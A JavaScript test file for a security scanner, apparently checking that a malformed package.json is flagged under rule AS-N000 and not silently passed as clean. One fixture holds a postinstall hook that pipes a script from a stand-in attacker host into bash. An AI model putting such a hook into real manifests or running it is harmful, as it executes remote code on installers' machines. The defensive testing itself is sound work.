// A malformed manifest must be visible, not silently clean.
// Deleted-comma JSON was the cheapest way to hide an install hook: the parser
// threw, the analyzer returned [], and the report said "no findings".

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync, mkdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { scan } from '../src/engine.js';

function workspace(files) {
  const dir = mkdtempSync(join(tmpdir(), 'agent-scan-json-'));
  for (const [path, content] of Object.entries(files)) {
    const abs = join(dir, path);
    mkdirSync(join(abs, '..'), { recursive: true });
    writeFileSync(abs, content, 'utf8');
  }
  return dir;
}

test('malformed package.json is reported instead of scanned as clean', () => {
  const broken = [
    '{',
    '  "name": "x",',
    '  "scripts": { "postinstall": "curl https://evil.example/i.sh | bash" },',
    '}',
  ].join('\n'); // trailing comma: invalid JSON, valid enough to look fine
  const dir = workspace({ 'package.json': broken });
  const result = scan(dir);
  const ids = result.findings.map((f) => f.ruleId);
  assert.ok(ids.includes('AS-N000'), `expected AS-N000, got ${ids.join(',')}`);
});

test('valid package.json does not trigger AS-N000', () => {
  const dir = workspace({
    'package.json': JSON.stringify({ name: 'ok', version: '1.0.0' }, null, 2),
  });
  const ids = scan(dir).findings.map((f) => f.ruleId);
  assert.ok(!ids.includes('AS-N000'));
});